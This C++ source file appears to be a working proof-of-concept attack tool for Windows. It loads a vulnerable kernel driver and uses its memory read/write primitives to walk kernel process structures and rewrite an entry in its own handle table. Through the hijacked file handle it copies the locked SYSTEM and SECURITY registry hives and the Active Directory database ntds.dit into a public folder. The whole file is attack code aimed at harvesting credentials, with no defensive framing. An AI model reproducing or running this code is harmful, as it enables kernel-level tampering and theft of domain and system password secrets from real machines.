#include <iostream>
#include <Windows.h>
#include <winternl.h>
#include <TlHelp32.h>
#include <algorithm>
#include <vector>
#include "DrvOps.h"
#include "GetOffsets.h"
#include "GetFileObjects.h"

typedef struct _SYSTEM_HANDLE_TABLE_ENTRY_INFO {
    USHORT UniqueProcessId;
    USHORT CreatorBackTraceIndex;
    UCHAR  ObjectTypeIndex;
    UCHAR  HandleAttributes;
    USHORT HandleValue;
    PVOID  Object;
    ULONG  GrantedAccess;
} SYSTEM_HANDLE_TABLE_ENTRY_INFO, * PSYSTEM_HANDLE_TABLE_ENTRY_INFO;

typedef struct _SYSTEM_HANDLE_INFORMATION {
    ULONG HandleCount;
    SYSTEM_HANDLE_TABLE_ENTRY_INFO Handles[1];
} SYSTEM_HANDLE_INFORMATION, * PSYSTEM_HANDLE_INFORMATION;

using namespace std;

struct offsets {
    ULONG64 ActiveProcessLinks;
    ULONG64 UniqueProcessId;
    ULONG64 ObjectTable;
    ULONG64 PsInitialSystemProcess;
    DWORD64 ObHeaderCookie;
} g_offsets = {};

typedef struct _SYSTEM_MODULE_ENTRY {
    HANDLE Section;
    PVOID MappedBase;
    PVOID ImageBase;
    ULONG ImageSize;
    ULONG Flags;
    USHORT LoadOrderIndex;
    USHORT InitOrderIndex;
    USHORT LoadCount;
    USHORT OffsetToFileName;
    UCHAR FullPathName[256];
} SYSTEM_MODULE_ENTRY, * PSYSTEM_MODULE_ENTRY;

typedef struct _SYSTEM_MODULE_INFORMATION {
    ULONG Count;
    SYSTEM_MODULE_ENTRY Modules[1];
} SYSTEM_MODULE_INFORMATION, * PSYSTEM_MODULE_INFORMATION;

struct KernelDriver {
    std::string Name;
    uintptr_t BaseAddress;
    uint32_t Size;
};

typedef NTSTATUS(NTAPI* pNtQuerySystemInformation)(
    SYSTEM_INFORMATION_CLASS SystemInformationClass,
    PVOID SystemInformation,
    ULONG SystemInformationLength,
    PULONG ReturnLength
    );

DWORD64 GetNtoskrnlBase(const std::vector<KernelDriver>& drivers) {
    for (const auto& drv : drivers) {
        std::string nameLower = drv.Name;
        std::transform(nameLower.begin(), nameLower.end(), nameLower.begin(), ::tolower);
        if (nameLower.find("ntoskrnl.exe") != std::string::npos ||
            nameLower.find("ntkrnl") != std::string::npos)
            return (DWORD64)drv.BaseAddress;
    }
    return 0;
}

std::vector<KernelDriver> GetSortedKernelDrivers() {
    std::vector<KernelDriver> driverList;
    auto NtQuerySystemInformation = (pNtQuerySystemInformation)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "NtQuerySystemInformation");
    if (!NtQuerySystemInformation) return driverList;

    ULONG len = 0;
    const int SystemModuleInformation = 11;
    NtQuerySystemInformation((SYSTEM_INFORMATION_CLASS)SystemModuleInformation, NULL, 0, &len);

    std::vector<BYTE> buffer(len);
    NTSTATUS status = NtQuerySystemInformation(
        (SYSTEM_INFORMATION_CLASS)SystemModuleInformation, buffer.data(), len, &len);
    if (status != 0) return driverList;

    auto mods = reinterpret_cast<PSYSTEM_MODULE_INFORMATION>(buffer.data());
    for (ULONG i = 0; i < mods->Count; i++) {
        SYSTEM_MODULE_ENTRY& entry = mods->Modules[i];
        KernelDriver drv;
        drv.BaseAddress = reinterpret_cast<uintptr_t>(entry.ImageBase);
        drv.Size = entry.ImageSize;
        const char* nameStart = reinterpret_cast<const char*>(entry.FullPathName) + entry.OffsetToFileName;
        drv.Name = std::string(nameStart);
        driverList.push_back(drv);
    }

    std::sort(driverList.begin(), driverList.end(), [](const KernelDriver& a, const KernelDriver& b) {
        return a.BaseAddress < b.BaseAddress;
        });
    return driverList;
}

DWORD64 getEPROCESS(HANDLE drv, DWORD64 ntoskrnlBase, DWORD pid) {
    if (ntoskrnlBase == 0) { std::cerr << "Failed ntoskrnl base" << endl; return 0; }

    DWORD64 initialSystemProcess = ntoskrnlBase + g_offsets.PsInitialSystemProcess;
    cout << "PsInitialSystemProcess address " << hex << initialSystemProcess << endl;
    getchar(); getchar();

    DWORD64 systemEPROCESS = 0;
    ReadPrimitive(drv, &systemEPROCESS, (LPVOID)(uintptr_t)initialSystemProcess, sizeof(DWORD64));
    cout << "System EPROCESS: " << hex << systemEPROCESS << endl;

    DWORD systemPid = 0;
    ReadPrimitive(drv, &systemPid, (LPVOID)(uintptr_t)(systemEPROCESS + g_offsets.UniqueProcessId), sizeof(DWORD));
    cout << "System PID: " << systemPid << endl;
    if (systemPid == pid) return systemEPROCESS;

    DWORD64 headList = systemEPROCESS + g_offsets.ActiveProcessLinks;
    DWORD64 firstProcess = 0;
    ReadPrimitive(drv, &firstProcess, (LPVOID)(uintptr_t)headList, sizeof(DWORD64));

    DWORD64 currentProcess = firstProcess;
    int counter = 0;
    getchar();
    while (currentProcess != headList && counter < 5000) {
        counter++;
        DWORD64 eprocess = currentProcess - g_offsets.ActiveProcessLinks;
        DWORD currentPid = 0;
        ReadPrimitive(drv, &currentPid, (LPVOID)(uintptr_t)(eprocess + g_offsets.UniqueProcessId), sizeof(DWORD));
        if (currentPid == pid) { cout << "EPROCESS found: " << hex << eprocess << endl; return eprocess; }
        DWORD64 nextProcess = 0;
        ReadPrimitive(drv, &nextProcess, (LPVOID)(uintptr_t)currentProcess, sizeof(DWORD64));
        currentProcess = nextProcess;
    }
    return 0;
}

BOOL EnableSeDebugPrivilege() {
    HANDLE hToken;
    TOKEN_PRIVILEGES tp;
    LUID luid;
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken)) return FALSE;
    if (!LookupPrivilegeValue(NULL, SE_DEBUG_NAME, &luid)) { CloseHandle(hToken); return FALSE; }
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Luid = luid;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(hToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);
    CloseHandle(hToken);
    return TRUE;
}

BOOL redirectAndCopy(HANDLE drv, HANDLE hVictim, DWORD64 entryAddress, DWORD64 lowQword, const wchar_t* targetPath, const wchar_t* destPath) {
    // 1. Get _FILE_OBJECT* of target
    DWORD64 fileObj = getFileObjectByName(drv, targetPath);
    if (fileObj == 0) { printf("[-] getFileObjectByName failed for %ws\n", targetPath); return FALSE; }
    printf("[+] FILE_OBJECT: %llX\n", fileObj);

    // 2. Encode new LowQword
    DWORD64 fileObjectHeader = fileObj - 0x30;
    DWORD64 metadataBits = lowQword & 0xFFFFFULL;
    DWORD64 objectPointerBits = (fileObjectHeader >> 4) & 0xFFFFFFFFFFFULL;
    DWORD64 newLowQword = (objectPointerBits << 20) | metadataBits;
    printf("[+] Original lowQword: %llX\n", lowQword);
    printf("[+] New      lowQword: %llX\n", newLowQword);

    // 3. Patch, LowQword only, no HighQword touch
    WritePrimitive(drv, (LPVOID)(uintptr_t)entryAddress, &newLowQword, sizeof(DWORD64));
    printf("[+] LowQword patched\n");

    // 4. Verify
    wchar_t resolvedPath[MAX_PATH] = {};
    DWORD len = GetFinalPathNameByHandleW(hVictim, resolvedPath, MAX_PATH, VOLUME_NAME_DOS);
    if (len > 0) wprintf(L"[+] Handle resolves to: %s\n", resolvedPath);
    else         printf("[-] GetFinalPathNameByHandleW failed: %d\n", GetLastError());

    // 5. Copy via OVERLAPPED reads (aligned buffer for Direct I/O)
    HANDLE hDest = CreateFileW(destPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hDest == INVALID_HANDLE_VALUE) {
        printf("[-] Failed to create dest: %d\n", GetLastError());
        // Restore before returning
        WritePrimitive(drv, (LPVOID)(uintptr_t)entryAddress, &lowQword, sizeof(DWORD64));
        return FALSE;
    }

    const DWORD SECTOR = 4096;
    const DWORD CHUNK = SECTOR * 16;
    BYTE* chunk = (BYTE*)VirtualAlloc(NULL, CHUNK, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!chunk) { CloseHandle(hDest); return FALSE; }

    DWORD64 offset = 0;
    DWORD   totalWritten = 0;

    while (TRUE) {
        OVERLAPPED ov = {};
        ov.Offset = (DWORD)(offset & 0xFFFFFFFF);
        ov.OffsetHigh = (DWORD)(offset >> 32);
        ov.hEvent = CreateEvent(NULL, TRUE, FALSE, NULL);

        DWORD bytesRead = 0;
        BOOL  readOk = ReadFile(hVictim, chunk, CHUNK, NULL, &ov);
        DWORD err = GetLastError();

        if (!readOk && err == ERROR_IO_PENDING) {
            if (WaitForSingleObject(ov.hEvent, 10000) == WAIT_TIMEOUT) {
                printf("[-] Timeout at offset 0x%llX\n", offset);
                CloseHandle(ov.hEvent);
                break;
            }
            readOk = GetOverlappedResult(hVictim, &ov, &bytesRead, FALSE);
            err = GetLastError();
        }
        else if (readOk) {
            GetOverlappedResult(hVictim, &ov, &bytesRead, FALSE);
            err = GetLastError();
        }

        CloseHandle(ov.hEvent);

        if (!readOk || bytesRead == 0) {
            printf("[*] EOF at offset 0x%llX | err: %d\n", offset, err);
            break;
        }

        DWORD written = 0;
        WriteFile(hDest, chunk, bytesRead, &written, NULL);
        totalWritten += written;
        offset += bytesRead;
        printf("[+] %ws: offset 0x%llX | chunk %d | total %d\r", destPath, offset, bytesRead, totalWritten);

        if (bytesRead < CHUNK) break;
    }

    VirtualFree(chunk, 0, MEM_RELEASE);
    CloseHandle(hDest);
    printf("\n[+] Done: %ws = %d bytes\n", destPath, totalWritten);

    // 6. Restore original LowQword
    WritePrimitive(drv, (LPVOID)(uintptr_t)entryAddress, &lowQword, sizeof(DWORD64));
    printf("[+] LowQword restored\n");

    return totalWritten > 0;
}

int main() {
    EnableSeDebugPrivilege();

    // Offsets
    KernelOffsets off{};
    if (!ResolveKernelOffsets(off)) { printf("[-] Offsets failed\n"); return 1; }
    g_offsets.ObjectTable = off.ObjectTable;
    g_offsets.ActiveProcessLinks = off.ActiveProcessLinks;
    g_offsets.UniqueProcessId = off.UniqueProcessId;
    g_offsets.PsInitialSystemProcess = off.PsInitialSystemProcess;
    g_offsets.ObHeaderCookie = off.ObHeaderCookie;
    printf("[+] Offsets OK | ObjectTable: 0x%llX\n", g_offsets.ObjectTable);

    // ntoskrnl base
    vector<KernelDriver> drivers = GetSortedKernelDrivers();
    DWORD64 ntoskrnlBase = GetNtoskrnlBase(drivers);
    printf("[+] ntoskrnl: 0x%llX\n", ntoskrnlBase);
    getchar();

    HANDLE drv = openVulnDriver();
    DWORD  pid = GetCurrentProcessId();

    // EPROCESS of current process (to find our handle table)
    DWORD64 eprocess = getEPROCESS(drv, ntoskrnlBase, pid);
    if (!eprocess) { printf("[-] EPROCESS failed\n"); return 1; }

    // Victim handle: File type, GENERIC_READ, OVERLAPPED
    HANDLE hVictim = CreateFileW(L"C:\\Windows\\System32\\notepad.exe", GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, FILE_FLAG_OVERLAPPED, NULL);
    if (hVictim == INVALID_HANDLE_VALUE) { printf("[-] hVictim failed\n"); return 1; }
    printf("[+] hVictim: 0x%p\n", hVictim);

    // Locate handle table
    DWORD64 objectTableAddr = eprocess + g_offsets.ObjectTable;
    DWORD64 handleTablePtr = 0;
    ReadPrimitive(drv, &handleTablePtr, (LPVOID)(uintptr_t)objectTableAddr, sizeof(DWORD64));

    DWORD64 tableCode = 0;
    ReadPrimitive(drv, &tableCode, (LPVOID)(uintptr_t)(handleTablePtr + 0x8), sizeof(DWORD64));
    DWORD64 tableBase = tableCode & ~0x3ULL;
    printf("[+] TableBase: 0x%llX\n", tableBase);
    getchar();

    // Entry address for hVictim
    DWORD64 handleValue = (DWORD64)hVictim;
    DWORD64 entryAddress = tableBase + (handleValue / 4) * 16;
    printf("[+] Entry: 0x%llX\n", entryAddress);

    // Read original LowQword (needed for restore and metadata bits)
    DWORD64 lowQword = 0;
    ReadPrimitive(drv, &lowQword, (LPVOID)(uintptr_t)entryAddress, sizeof(DWORD64));
    printf("[+] Original LowQword: 0x%llX\n", lowQword);
    getchar();

    // Copy SYSTEM
    printf("\nCopying SYSTEM\n");
    redirectAndCopy(drv, hVictim, entryAddress, lowQword, L"C:\\Windows\\System32\\config\\SYSTEM", L"C:\\Users\\Public\\SYSTEM.bak");

    // Reread lowQword after restore (should be original again)
    ReadPrimitive(drv, &lowQword, (LPVOID)(uintptr_t)entryAddress, sizeof(DWORD64));

    // Copy ntds 
    printf("\nCopying NTDS.dit\n");
    redirectAndCopy(drv, hVictim, entryAddress, lowQword, L"C:\\Windows\\NTDS\\ntds.dit", L"C:\\Users\\Public\\ntds.dit");

    // Copy security
    printf("\nCopying SECURITY\n");
    redirectAndCopy(drv, hVictim, entryAddress, lowQword, L"C:\\Windows\\System32\\config\\SECURITY", L"C:\\Users\\Public\\SECURITY.bak");

    CloseHandle(hVictim);
    CloseHandle(drv);

    printf("\n[+] All done. Files at C:\\Users\\Public\\\n");
    getchar();
    return 0;
}